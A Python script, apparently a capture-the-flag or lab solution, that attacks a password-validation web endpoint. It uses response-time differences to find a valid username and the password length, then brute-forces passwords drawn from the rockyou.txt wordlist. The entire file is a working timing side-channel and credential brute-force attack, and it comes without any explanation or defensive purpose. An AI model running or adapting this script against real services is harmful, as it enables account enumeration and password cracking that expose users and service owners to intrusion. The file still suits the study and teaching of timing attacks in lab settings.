import requests
import time

# endpoint for the password validator
# URL = "http://localhost:5962/validate-password"
URL = "http://2f234c21-cdba-460f-9764-a96cf5b6c163.74.113.234.79.nip.io:8880/validate-password"

# path to the rockyou.txt file
ROCKYOU_PATH = "rockyou.txt"

def measure_response_time(username, password):
    # measuring the response time for a given username and password
    start_time = time.time()
    response = requests.post(URL, json={"username": username, "password": password})
    end_time = time.time()
    return end_time - start_time, response

def find_credentials(username_length, password_substring):
    with open(ROCKYOU_PATH, "r", encoding="latin-1") as file:
        username_candidates = [line.strip() for line in file if len(line.strip()) == username_length]

    with open(ROCKYOU_PATH, "r", encoding="latin-1") as file:
        password_candidates = [line.strip() for line in file if password_substring in line.strip()]
    
    passLen = -1

    for username in username_candidates:
        response_time, response = measure_response_time(username, "sorandpass")
        print(f"Testing username: {username}, Response time: {response_time:.4f} seconds")
        if response_time > 2.5:  # make sure to adjust the threshold based on observed timing
            if(not (passLen+1)):
                for l in range(0, 100):
                    response_time, response = measure_response_time(username, "a"*l)
                    print(f"Testing password length {l}: {response_time:.4f} seconds")
                    print(f"Response: {response.json()}")
                    print(username, "a"*l)
                    if response_time > 3.5:  # adjust threshold based on observed timing
                        passLen = l
                        print(f"Found password length: {passLen}")
                        break
                with open(ROCKYOU_PATH, "r", encoding="latin-1") as file:
                    password_candidates = [line.strip() for line in file if len(line.strip()) == passLen and password_substring in line.strip()]
            for password in password_candidates:
                response_time, response = measure_response_time(username, password)
                print(f"Testing password: {password}, Response time: {response_time:.4f} seconds")
                if response.status_code == 200 and response.json().get("success"):
                    return username, password
    return None, None

def main():
    username_length = 45
    password_substring = "them"

    print("Finding the correct username and password...")
    username, password = find_credentials(username_length, password_substring)

    if username and password:
        print(f"Found credentials! Username: {username}, Password: {password}")
    else:
        print("Failed to find the correct credentials.")

if __name__ == "__main__":
    main()
